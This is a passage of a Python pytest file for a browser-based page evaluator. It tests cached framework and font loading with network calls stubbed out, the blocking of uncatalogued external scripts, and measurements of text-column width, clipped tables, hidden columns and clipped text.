def test_a_download_failure_fails_fast_naming_the_url(run_dir: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A catalog URL that fails to download must raise instead of silently evaluating a broken page."""
    from wra.browser import evaluator as evaluator_module

    cache_dir = tmp_path / "cache"
    js_url = "https://cdn.example.test/framework.js"
    frameworks = FrameworkConfig(js=[Framework(name="Test", cdn=js_url, tag="script")])

    def fake_ensure_cached_path_for_url(url, extension, cache_dir):
        raise RuntimeError(f"Failed to download framework asset for browser evaluation: {url} (boom)")

    monkeypatch.setattr(evaluator_module, "ensure_cached_path_for_url", fake_ensure_cached_path_for_url)
    html = f'<html><body><script src="{js_url}"></script></body></html>'
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="desktop", width=800, height=600)])
    with pytest.raises(RuntimeError, match=re.escape(js_url)):
        BrowserEvaluator(config, frameworks=frameworks, cache_dir=cache_dir).evaluate(html=html, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)


def test_an_uncataloged_external_script_is_recorded_as_blocked(run_dir: Path) -> None:
    """A CDN URL that isn't in the framework catalog is still blocked, but now surfaced instead of silently swallowed."""
    external_url = "https://cdn.jsdelivr.net/npm/some-lib@1.0/dist/lib.min.js"
    html = f'<html><body><script src="{external_url}"></script></body></html>'
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="desktop", width=800, height=600)])
    result = BrowserEvaluator(config).evaluate(html=html, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)
    assert result.blocked_external_resources == [external_url]


def test_the_gsap_scrolltrigger_plugin_is_cached_alongside_gsap_core() -> None:
    frameworks = FrameworkConfig(js=[Framework(name="GSAP", cdn="https://cdn.jsdelivr.net/npm/gsap@3.15/dist/gsap.min.js", tag="script")])

    assert iter_framework_urls(frameworks) == [
        ("https://cdn.jsdelivr.net/npm/gsap@3.15/dist/gsap.min.js", ".js"),
        ("https://cdn.jsdelivr.net/npm/gsap@3.15/dist/ScrollTrigger.min.js", ".js"),
    ]


def test_the_bootstrap_js_bundle_is_cached_alongside_bootstrap_css() -> None:
    frameworks = FrameworkConfig(css=[Framework(name="Bootstrap", cdn="https://cdn.jsdelivr.net/npm/bootstrap@5.3.8/dist/css/bootstrap.min.css", tag="link")])

    assert iter_framework_urls(frameworks) == [
        ("https://cdn.jsdelivr.net/npm/bootstrap@5.3.8/dist/css/bootstrap.min.css", ".css"),
        ("https://cdn.jsdelivr.net/npm/bootstrap@5.3.8/dist/js/bootstrap.bundle.min.js", ".js"),
    ]


def test_the_saved_output_html_keeps_the_original_cdn_url(run_dir: Path, tmp_path: Path) -> None:
    """The rewrite must only ever touch the browser-evaluation copy of the page."""
    cache_dir = tmp_path / "cache"
    css_url = "https://cdn.example.test/framework.css"
    frameworks = FrameworkConfig(css=[Framework(name="Test", cdn=css_url, tag="link")])
    cached = cached_path_for_url(css_url, ".css", cache_dir)
    cached.parent.mkdir(parents=True, exist_ok=True)
    cached.write_text("h1 { color: red; }", encoding="utf-8")
    html = f'<html><head><link rel="stylesheet" href="{css_url}"></head><body><h1>Hi</h1></body></html>'
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="desktop", width=800, height=600)])
    BrowserEvaluator(config, frameworks=frameworks, cache_dir=cache_dir).evaluate(html=html, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)
    assert css_url in html
    assert not list(run_dir.glob(f"{FRAMEWORK_CACHE_DIRNAME}_*"))
    assert not (run_dir / PREVIEW_NAME).exists()


def test_a_cached_google_font_resolves_locally_without_network(run_dir: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """The rewrite lets a cached web font load instead of aborting - no real
    network call is made; fetch_cached is stubbed to serve pre-seeded files."""
    from wra.browser import evaluator as evaluator_module

    css_url = "https://fonts.googleapis.com/css2?family=Test+Font&display=swap"
    font_url = "https://fonts.gstatic.com/s/testfont/v1/abc.woff2"
    seeded_css = tmp_path / "seeded.css"
    seeded_css.write_text(f"@font-face{{font-family:'Test Font';src:url({font_url}) format('woff2');}}", encoding="utf-8")
    seeded_font = tmp_path / "seeded.woff2"
    seeded_font.write_bytes(b"\x00fake-font-bytes")

    def fake_fetch_cached(url, cache_dir, **kwargs):
        if url == css_url:
            return seeded_css
        if url == font_url:
            return seeded_font
        return None

    monkeypatch.setattr(evaluator_module, "fetch_cached", fake_fetch_cached)
    html = f'<html><head><link rel="stylesheet" href="{css_url}"></head><body><h1>Hi</h1></body></html>'
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="desktop", width=800, height=600)])
    result = BrowserEvaluator(config).evaluate(html=html, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)

    assert result.viewports[0].page_errors == []
    assert result.blocked_external_resources == []
    assert not list(run_dir.glob(f"{evaluator_module.HTTP_CACHE_DIRNAME}_*"))


def test_a_cached_pretendard_font_resolves_locally_without_network(run_dir: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from wra.browser import evaluator as evaluator_module

    css_url = "https://cdn.jsdelivr.net/npm/pretendard@1.3.9/dist/web/variable/pretendardvariable-dynamic-subset.min.css"
    font_url = "https://cdn.jsdelivr.net/npm/pretendard@1.3.9/dist/web/variable/woff2-dynamic-subset/PretendardVariable.subset.1.woff2"
    seeded_css = tmp_path / "seeded.css"
    seeded_css.write_text(
        "@font-face{font-family:'Pretendard Variable';font-weight:45 920;"
        "src:url(woff2-dynamic-subset/PretendardVariable.subset.1.woff2) format('woff2-variations');unicode-range:U+0-FF;}",
        encoding="utf-8",
    )
    seeded_font = tmp_path / "seeded.woff2"
    seeded_font.write_bytes(b"\x00fake-font-bytes")

    def fake_fetch_cached(url, cache_dir, **kwargs):
        if url == css_url:
            return seeded_css
        if url == font_url:
            return seeded_font
        return None

    monkeypatch.setattr(evaluator_module, "fetch_cached", fake_fetch_cached)
    html = f'<html><head><link rel="stylesheet" href="{css_url}"></head><body><h1>Hi</h1></body></html>'
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="desktop", width=800, height=600)])
    result = BrowserEvaluator(config).evaluate(html=html, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)

    assert result.viewports[0].page_errors == []
    assert result.blocked_external_resources == []
    assert not list(run_dir.glob(f"{evaluator_module.HTTP_CACHE_DIRNAME}_*"))


def test_css_url_count_beyond_the_per_page_cap_is_not_all_fetched(run_dir: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A page emitting far more distinct family URLs than the cap must only
    trigger a bounded number of fetches (CWE-770)."""
    from wra.browser import evaluator as evaluator_module

    seeded_css = tmp_path / "seeded.css"
    seeded_css.write_text("body{font-family:'Test Font'}", encoding="utf-8")
    calls = []

    def fake_fetch_cached(url, cache_dir, **kwargs):
        calls.append(url)
        return seeded_css

    monkeypatch.setattr(evaluator_module, "fetch_cached", fake_fetch_cached)
    links = "".join(
        f'<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Font{i}">'
        for i in range(evaluator_module.MAX_CSS_URLS_PER_PAGE + 20)
    )
    html = f"<html><head>{links}</head><body><h1>Hi</h1></body></html>"
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="desktop", width=800, height=600)])
    BrowserEvaluator(config).evaluate(html=html, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)

    assert len(calls) == evaluator_module.MAX_CSS_URLS_PER_PAGE


def test_web_font_localization_can_be_disabled(run_dir: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from wra.browser import evaluator as evaluator_module

    calls = []
    monkeypatch.setattr(evaluator_module, "fetch_cached", lambda *a, **k: calls.append(a) or None)
    css_url = "https://fonts.googleapis.com/css2?family=Test+Font"
    html = f'<html><head><link rel="stylesheet" href="{css_url}"></head><body><h1>Hi</h1></body></html>'
    config = BrowserConfig(enabled=True, localize_web_fonts=False, viewports=[BrowserViewport(name="desktop", width=800, height=600)])
    BrowserEvaluator(config).evaluate(html=html, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)
    assert calls == []


def test_an_unresolvable_font_url_still_aborts_like_today(run_dir: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A cache-miss/fetch-failure (stubbed here, never a real network call)
    must leave the URL untouched so the route handler aborts it as before."""
    from wra.browser import evaluator as evaluator_module

    monkeypatch.setattr(evaluator_module, "fetch_cached", lambda *a, **k: None)
    css_url = "https://fonts.googleapis.com/css2?family=Nonexistent"
    html = f'<html><head><link rel="stylesheet" href="{css_url}"></head><body><h1>Hi</h1></body></html>'
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="desktop", width=800, height=600)])
    result = BrowserEvaluator(config).evaluate(html=html, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)
    assert result.failed_viewports == []
    assert not list(run_dir.glob(f"{evaluator_module.HTTP_CACHE_DIRNAME}_*"))


def test_all_viewports_failing_raises(run_dir: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    def always_fail(self, url, **kwargs):
        raise RuntimeError("boom")

    monkeypatch.setattr(pw.Page, "goto", always_fail)
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="desktop", width=800, height=600)])
    with pytest.raises(RuntimeError):
        BrowserEvaluator(config).evaluate(html=PAGE, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)


def _narrow_section(width: int) -> str:
    return f'<section style="min-height:200px"><div style="max-width:{width}px;margin:0 auto"><p>{"Lorem ipsum dolor sit amet consectetur. " * 30}</p></div></section>'


def _wide_text_page(width: int, extra: str = "") -> str:
    return f'<!DOCTYPE html><html><body style="margin:0">{extra}<main>{_narrow_section(width)}{_narrow_section(width)}</main></body></html>'


def test_a_narrow_text_column_is_measured_below_the_threshold(run_dir: Path) -> None:
    result = _evaluate(_wide_text_page(420), run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert 300 <= result.wide_text_width_median <= 440


def test_a_wide_text_layout_is_measured_above_the_threshold(run_dir: Path) -> None:
    result = _evaluate(_wide_text_page(1200), run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.wide_text_width_median >= 1000


def test_prose_measure_does_not_replace_section_width(run_dir: Path) -> None:
    prose = "This editorial paragraph has a readable line length on large displays. " * 25
    html = f'<html><body><main><section style="max-width:1280px;min-height:230px;margin:auto"><p style="max-width:65ch">{prose}</p></section></main></body></html>'
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="Desktop Wide", width=1440, height=900)])
    result = BrowserEvaluator(config).evaluate(html=html, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)
    assert result.wide_text_width_median == 1280
    assert result.viewports[0].name == "Desktop Wide"
    assert Path(result.viewports[0].screenshot_path).name == "viewport-1.png"


def test_a_full_width_heading_inside_a_wide_container_widens_the_layout_column(run_dir: Path) -> None:
    section = f'<section style="min-height:200px"><div style="max-width:1280px;margin:0 auto"><h2>Heading</h2><p style="max-width:40ch">{"Lorem ipsum dolor sit amet consectetur. " * 30}</p></div></section>'
    page = f'<!DOCTYPE html><html><body style="margin:0"><main>{section}{section}</main></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert 1250 <= result.wide_text_width_median <= 1290
    assert result.wide_text_width_limiters == []


def test_the_binding_max_width_is_reported_as_a_limiter(run_dir: Path) -> None:
    result = _evaluate(_wide_text_page(420), run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.wide_text_width_limiters == ["div[style] {max-width: 420px} = 420px"]


def test_a_border_box_padded_container_is_the_first_limiter_not_its_child(run_dir: Path) -> None:
    section = f'<section style="min-height:200px"><div class="c" style="max-width:704px;padding:0 24px;margin:0 auto"><div class="grid"><h2>Heading</h2></div><div class="grid"><h3>Sub</h3></div></div></section>'
    page = f'<!DOCTYPE html><html><head><style>*{{box-sizing:border-box}}</style></head><body style="margin:0"><main>{section}{section}</main></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.wide_text_width_limiters == ["div.c[style] {max-width: 704px} = 704px"]


def test_a_ch_limited_paragraph_is_not_listed_as_a_limiter(run_dir: Path) -> None:
    section = f'<section style="min-height:200px"><div style="max-width:900px;margin:0 auto"><p style="max-width:30ch">{"Lorem ipsum dolor sit amet consectetur. " * 30}</p></div></section>'
    page = f'<!DOCTYPE html><html><body style="margin:0"><main>{section}{section}</main></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.wide_text_width_limiters == ["div[style] {max-width: 900px} = 900px"]


def test_a_fixed_width_container_is_reported_as_a_limiter(run_dir: Path) -> None:
    section = f'<section style="min-height:200px"><div class="box" style="width:min(100% - 40px, 700px);margin:0 auto"><p>{"Lorem ipsum dolor sit amet consectetur. " * 30}</p></div></section>'
    page = f'<!DOCTYPE html><html><body style="margin:0"><main>{section}{section}</main></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.wide_text_width_limiters == ["div.box[style] {width: min(100% - 40px, 700px)} = 700px"]


def test_a_two_column_grid_inside_a_wide_container_is_not_a_narrow_column(run_dir: Path) -> None:
    text = "Lorem ipsum dolor sit amet consectetur. " * 30
    section = f'<section style="min-height:200px"><div class="w"><div class="g"><div><p>{text}</p></div><div><p>{text}</p></div></div></div></section>'
    css = ".w{max-width:1280px;margin:0 auto}.g{display:grid;grid-template-columns:1fr 1fr;gap:20px}"
    page = f'<!DOCTYPE html><html><head><style>{css}</style></head><body style="margin:0"><main>{section}{section}{section}</main></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.wide_text_width_median >= 960
    assert result.wide_text_width_limiters == []


def test_rem_max_widths_on_hero_and_body_are_named_by_their_authored_rule(run_dir: Path) -> None:
    text = "Lorem ipsum dolor sit amet consectetur. " * 30
    hero = f'<section style="min-height:200px"><div class="hero-inner"><h1>Hero</h1><p>{text}</p></div></section>'
    body = f'<section style="min-height:200px"><div class="body"><p>{text}</p></div></section>'
    css = ".hero-inner{max-width:46rem;margin:0 auto}.body{max-width:46rem;margin:0 auto}"
    page = f'<!DOCTYPE html><html><head><style>{css}</style></head><body style="margin:0"><main>{hero}{body}{body}</main></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert any(limiter.startswith(".hero-inner {max-width: 46rem}") for limiter in result.wide_text_width_limiters)
    assert any(limiter.startswith(".body {max-width: 46rem}") for limiter in result.wide_text_width_limiters)


def test_a_width_100_override_of_the_container_is_reported_as_overwide(run_dir: Path) -> None:
    text = "Lorem ipsum dolor sit amet consectetur. " * 30
    hero = f'<section style="min-height:200px"><div class="container hero-inner"><h1>Hero</h1><p>{text}</p></div></section>'
    css = ".container{width:min(1440px,100% - 48px);margin-inline:auto}.hero-inner{width:100%}"
    page = f'<!DOCTYPE html><html><head><style>{css}</style></head><body style="margin:0"><main>{hero}{hero}</main></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.wide_text_width_overwide >= 1
    assert any(limiter.startswith(".hero-inner {width: 100%} overriding .container {width: min(1440px, 100% - 48px)}") for limiter in result.wide_text_width_overwide_limiters)


def test_a_container_within_the_cap_with_full_bleed_background_is_not_overwide(run_dir: Path) -> None:
    text = "Lorem ipsum dolor sit amet consectetur. " * 30
    band = f'<section class="band" style="min-height:200px"><div class="container"><h2>Band</h2><p>{text}</p></div></section>'
    css = ".container{width:min(1440px,100% - 48px);margin-inline:auto}.band{background:#123;color:#fff;width:100%}"
    page = f'<!DOCTYPE html><html><head><style>{css}</style></head><body style="margin:0"><main>{band}{band}</main></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.wide_text_width_overwide == 0
    assert result.wide_text_width_overwide_limiters == []


def _padded_section_page(padding: str) -> str:
    text = "Lorem ipsum dolor sit amet consectetur. " * 30
    section = f'<section style="min-height:200px;padding:{padding}"><p>{text}</p></section>'
    return f'<!DOCTYPE html><html><body style="margin:0"><main>{section}{section}</main></body></html>'


def test_section_direct_text_with_large_inline_padding_is_measured_by_its_content_box(run_dir: Path) -> None:
    result = _evaluate(_padded_section_page("40px 15%"), run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert 1330 <= result.wide_text_width_median <= 1350
    assert result.wide_text_width_overwide == 0
    assert result.wide_text_width_overwide_limiters == []


def test_section_direct_text_with_padding_0_30_percent_is_a_narrow_column(run_dir: Path) -> None:
    result = _evaluate(_padded_section_page("0 30%"), run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert 760 <= result.wide_text_width_median <= 780
    assert result.wide_text_width_limiters == ["section[style] {padding: 0px 30%} = 768px"]


def test_with_fewer_than_three_sections_the_widest_one_is_the_measured_width(run_dir: Path) -> None:
    page = f'<!DOCTYPE html><html><body style="margin:0"><main>{_narrow_section(600)}{_narrow_section(1280)}</main></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert 1250 <= result.wide_text_width_median <= 1290


def test_repair_style_blocks_and_font_sheets_do_not_count_as_stylesheet_rules(run_dir: Path) -> None:
    html = '<!DOCTYPE html><html><head><style data-wra-repair="skeleton">body{margin:0}.a{color:red}</style><style>@font-face{font-family:X;src:local(Arial)}</style></head><body><p>hi</p></body></html>'
    result = _evaluate(html, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.viewports[0].stylesheet_rule_count == 0


def test_nav_and_fixed_elements_do_not_widen_the_text_width(run_dir: Path) -> None:
    ends = '<span>Left end</span><span>Right end</span>'
    nav = f'<nav style="display:flex;justify-content:space-between">{ends}</nav>'
    fixed = f'<div style="position:fixed;bottom:0;left:0;right:0;display:flex;justify-content:space-between">{ends}</div>'
    section = f'<section style="min-height:200px">{nav}{fixed}<div style="max-width:420px;margin:0 auto"><p>{"Lorem ipsum dolor sit amet consectetur. " * 30}</p></div></section>'
    page = f'<!DOCTYPE html><html><body style="margin:0"><main>{section}{section}</main></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert 300 <= result.wide_text_width_median <= 440


def test_a_page_without_main_and_without_sections_measures_nothing(run_dir: Path) -> None:
    result = _evaluate("<html><body><p>hi</p></body></html>", run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.wide_text_width_median is None


def test_the_wide_measurement_does_not_change_the_viewport_screenshots_or_metrics(run_dir: Path) -> None:
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="desktop", width=800, height=600), BrowserViewport(name="mobile", width=400, height=800)])
    result = BrowserEvaluator(config).evaluate(html=_wide_text_page(420), output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)

    assert [(viewport.viewport_width, viewport.scroll_width) for viewport in result.viewports] == [(800, 800), (400, 400)]
    assert all(viewport.screenshot_path and Path(viewport.screenshot_path).exists() for viewport in result.viewports)


def _table_page(wrapper_style: str, cell: str = "x" * 60, table_style: str = "width:430px") -> str:
    return f'<html><body style="margin:0"><div class="wrap" style="{wrapper_style}"><table class="plan" style="{table_style}"><tr><td>{cell}</td></tr></table></div></body></html>'


def test_a_table_wider_than_its_overflow_hidden_wrapper_is_reported(run_dir: Path) -> None:
    result = _evaluate_mobile(_table_page("overflow-x:hidden"), run_dir, run_dir / ".browser_tmp", asset_root=run_dir)
    tables = result.viewports[0].clipped_tables

    assert len(tables) == 1
    assert (tables[0].selector, tables[0].container, tables[0].overflow_x) == ("table.plan", "div.wrap", "hidden")
    assert tables[0].table_width > tables[0].container_width


def test_a_table_wider_than_its_overflow_auto_wrapper_is_reported_as_auto(run_dir: Path) -> None:
    result = _evaluate_mobile(_table_page("overflow-x:auto"), run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert [table.overflow_x for table in result.viewports[0].clipped_tables] == ["auto"]


def test_a_table_without_an_overflow_ancestor_is_not_reported(run_dir: Path) -> None:
    result = _evaluate_mobile(_table_page(""), run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.viewports[0].clipped_tables == []


def test_a_table_that_fits_its_wrapper_is_not_reported(run_dir: Path) -> None:
    page = _table_page("overflow-x:hidden", cell="x" * 200, table_style="width:100%;table-layout:fixed")
    page = page.replace("<td>", '<td style="overflow-wrap:anywhere">')
    result = _evaluate_mobile(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.viewports[0].clipped_tables == []


def test_a_clipped_table_is_not_checked_at_desktop_width(run_dir: Path) -> None:
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="desktop", width=1280, height=800)])
    page = _table_page("overflow-x:hidden;width:300px", table_style="width:600px")
    result = BrowserEvaluator(config).evaluate(html=page, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)

    assert result.viewports[0].clipped_tables == []


def test_a_table_that_is_its_own_scroller_is_reported_with_itself_as_container(run_dir: Path) -> None:
    page = _table_page("overflow-x:hidden", cell="x" * 300, table_style="display:block;overflow-x:auto;max-width:100%")
    result = _evaluate_mobile(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)
    tables = result.viewports[0].clipped_tables

    assert [(table.selector, table.container, table.overflow_x) for table in tables] == [("table.plan", "table.plan", "auto")]
    assert tables[0].table_width > tables[0].container_width


def _columns_page(widths: list[int], table_style: str = "min-width:600px", padding: str = "0") -> str:
    head = "".join(f'<th style="width:{width}px;padding:{padding};text-align:left">H{index}</th>' for index, width in enumerate(widths, 1))
    body = "".join(f'<td style="padding:{padding}">v{index}</td>' for index in range(1, len(widths) + 1))
    return f'<html><body style="margin:0"><div class="wrap" style="overflow-x:auto"><table class="plan" style="border-collapse:collapse;table-layout:fixed;{table_style}"><tr>{head}</tr><tr>{body}</tr></table></div></body></html>'


def _reported_tables(page: str, run_dir: Path):
    return _evaluate_mobile(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir).viewports[0].clipped_tables


def test_a_hidden_column_is_named(run_dir: Path) -> None:
    tables = _reported_tables(_columns_page([200, 200, 200], table_style="width:600px;min-width:600px"), run_dir)

    assert (tables[0].columns, tables[0].hidden_columns) == (3, ["H3"])


def test_a_small_table_that_fits_has_no_hidden_column(run_dir: Path) -> None:
    assert _reported_tables(_columns_page([100, 100, 100], table_style="width:300px"), run_dir) == []


def test_padding_past_the_edge_hides_no_column(run_dir: Path) -> None:
    page = '<html><body style="margin:0"><div style="overflow-x:auto"><table style="border-collapse:collapse"><tr><td style="padding:0">a</td><td style="padding:0 500px 0 0">b</td></tr></table></div></body></html>'
    tables = _reported_tables(page, run_dir)

    assert (len(tables), tables[0].columns, tables[0].hidden_columns) == (1, 2, [])


@pytest.mark.parametrize("last", [
    "Yr",
    "<div>Yr</div>",
    'Yr<span style="position:absolute;width:1px;height:1px;overflow:hidden;white-space:nowrap">a long label for screen readers only</span>',
    '<div style="width:40px;overflow:hidden;white-space:nowrap;text-overflow:ellipsis">Yr and a very long trailing remark that is cut</div>',
])
def test_only_visible_cell_content_makes_a_column_hidden(last: str, run_dir: Path) -> None:
    page = _columns_page([140, 140, 140], table_style="width:420px;min-width:420px").replace("v3</td>", f"{last}</td>").replace(">H3</th>", ">Y</th>")
    tables = _reported_tables(page, run_dir)

    assert (len(tables), tables[0].hidden_columns) == (1, [])


def test_hidden_column_names_follow_rowspan_and_skip_a_spanning_title_row(run_dir: Path) -> None:
    cols = '<col style="width:200px">' * 3
    rows = '<tr><th colspan="3">Title</th></tr><tr><th rowspan="2">Name</th><th>Role</th><th>Email</th></tr><tr><td>Lead</td><td>a@b.co</td></tr>'
    page = f'<html><body style="margin:0"><div style="overflow-x:auto"><table style="table-layout:fixed;width:600px;border-collapse:collapse"><colgroup>{cols}</colgroup>{rows}</table></div></body></html>'
    tables = _reported_tables(page, run_dir)

    assert (tables[0].columns, tables[0].hidden_columns) == (3, ["Email"])


def test_a_six_column_table_reports_its_column_count_and_hidden_columns(run_dir: Path) -> None:
    tables = _reported_tables(_columns_page([100] * 6, table_style="width:600px"), run_dir)

    assert tables[0].columns == 6
    assert tables[0].hidden_columns == ["H5", "H6"]


def test_a_table_inside_a_closed_details_is_not_reported(run_dir: Path) -> None:
    page = '<html><body style="margin:0"><div style="overflow-x:hidden"><details><summary>More</summary><table class="plan" style="width:600px"><tr><td>x</td></tr></table></details></div></body></html>'
    result = _evaluate_mobile(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.viewports[0].clipped_tables == []


def test_a_table_inside_a_zero_height_collapse_panel_is_not_reported(run_dir: Path) -> None:
    result = _evaluate_mobile(_table_page("overflow:hidden;height:0", table_style="width:600px"), run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.viewports[0].clipped_tables == []


LONG_URL = "(https://github.com/name0825/WRApipelinerepositorywithoutanybreakopportunity)"


def _clipped_text(html: str, run_dir: Path, width: int = 390):
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="view", width=width, height=844)])
    return BrowserEvaluator(config).evaluate(html=html, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir).viewports[0].clipped_text_elements


def test_a_card_grid_child_with_overflow_hidden_cuts_a_long_url(run_dir: Path) -> None:
    page = f'<html><body style="margin:0"><div class="project-grid" style="display:grid;grid-template-columns:1fr;gap:16px;padding:0 24px"><div class="card" style="overflow:hidden;border:1px solid #ccc;padding:16px"><h3>WRA</h3><p>{LONG_URL}</p></div></div></body></html>'

    found = _clipped_text(page, run_dir)

    assert len(found) == 1
    assert found[0].container == "div.project-grid > div.card"
    assert found[0].container_width < 390
    assert found[0].clipped_px > 100
    assert found[0].text.endswith("breakopportunity)")


def test_a_card_whose_nested_grid_track_outgrows_it_cuts_its_paragraphs(run_dir: Path) -> None:
    page = f'<html><body style="margin:0"><div class="project-card" style="overflow:hidden;border:1px solid #ccc;padding:16px"><div style="display:grid"><div><p>Short intro paragraph that wraps normally.</p><p>Repository: {LONG_URL}</p></div></div></div></body></html>'

    found = _clipped_text(page, run_dir)

    assert [item.container for item in found] == ["div.project-card"]
    assert found[0].clipped_px > 4


def test_text_cut_by_the_left_edge_is_reported(run_dir: Path) -> None:
    page = '<html><body style="margin:0"><div class="box" style="overflow:hidden;width:200px"><p style="white-space:nowrap;position:relative;left:-40px">Hello left side clipped</p></div></body></html>'

    found = _clipped_text(page, run_dir)

    assert len(found) == 1
    assert 30 <= found[0].clipped_px <= 45
    assert found[0].text.startswith("Hello")


def test_text_is_attributed_to_its_nearest_clipping_ancestor(run_dir: Path) -> None:
    page = f'<html><body style="margin:0"><div class="outer" style="overflow:hidden;width:360px"><div class="inner" style="overflow:hidden;width:200px"><p style="white-space:nowrap">{LONG_URL}</p></div></div></body></html>'

    assert [item.container for item in _clipped_text(page, run_dir)] == ["div.outer > div.inner"]


_CAROUSEL_SLIDES = '<div style="display:flex">{}</div>'.format("".join(f'<div style="flex:0 0 200px;white-space:nowrap">Slide {n} with a testimonial sentence</div>' for n in (1, 2, 3)))
_NOWRAP = f'<span style="white-space:nowrap">{LONG_URL}</span>'
_MONO = 'font:10px monospace;white-space:nowrap'
INTENDED_CLIPPING = {
    "ellipsis": f'<div style="overflow:hidden;width:200px;white-space:nowrap;text-overflow:ellipsis">{LONG_URL}</div>',
    "line-clamp": f'<div style="overflow:hidden;width:200px;display:-webkit-box;-webkit-line-clamp:2;-webkit-box-orient:vertical">{LONG_URL}</div>',
    "sr-only": f'<span style="position:absolute;width:1px;height:1px;overflow:hidden;clip:rect(0,0,0,0);white-space:nowrap">{LONG_URL}</span>',
    "aria-hidden": f'<div aria-hidden="true" style="overflow:hidden;width:200px">{_NOWRAP}</div>',
    "slides": f'<div style="overflow:hidden;width:300px">{_CAROUSEL_SLIDES}</div>',
    "slider-class": f'<div class="testimonial-slider" style="overflow:hidden;width:300px">{_NOWRAP}</div>',
    "marquee": f'<style>@keyframes run{{to{{transform:translateX(-50px)}}}}</style><div style="overflow:hidden;width:300px"><div style="animation:run 9s linear infinite;white-space:nowrap">{LONG_URL}</div></div>',
    "transformed-track": f'<div style="overflow:hidden;width:300px"><div style="transform:translateX(-80px);white-space:nowrap">{LONG_URL}</div></div>',
    "off-canvas": f'<div style="overflow:hidden;width:300px"><nav style="transform:translateX(-60%);width:260px;white-space:nowrap">{LONG_URL}</nav></div>',
    "fixed": f'<div style="overflow:hidden;width:200px"><nav style="position:fixed;left:0;white-space:nowrap">{LONG_URL}</nav></div>',
    "escaped-absolute": f'<div style="overflow:hidden;width:200px"><nav style="position:absolute;left:0;white-space:nowrap">{LONG_URL}</nav></div>',
    "collapsed-accordion": f'<div style="overflow:hidden;max-height:0">{_NOWRAP}</div>',
    "closed-details": f'<div style="overflow:hidden;width:200px"><details><summary>More</summary>{_NOWRAP}</details></div>',
    "fully-outside": '<div style="overflow:hidden;width:200px"><div style="margin-left:250px">Entirely beyond the edge</div></div>',
    "nearer-scroller": f'<div style="overflow:hidden;width:300px"><div style="overflow-x:auto">{_NOWRAP}</div></div>',
    "subpixel": f'<div style="overflow:hidden;width:calc(21ch - 2px);{_MONO}">{"x" * 21}</div>',
    "decorative-number": '<div style="overflow:hidden;width:300px;position:relative;height:100px"><span style="position:absolute;right:-10px;top:-20px;font-size:120px;opacity:.06">01</span></div>',
    "absolute-negative-offset": '<div style="overflow:hidden;width:300px;position:relative;height:100px"><span style="position:absolute;right:-60px;bottom:-4px;font-size:22px;white-space:nowrap">Decorative hero word</span></div>',
    "faint-backdrop": f'<div style="overflow:hidden;width:200px;opacity:1"><div style="opacity:.1;white-space:nowrap">{LONG_URL}</div></div>',
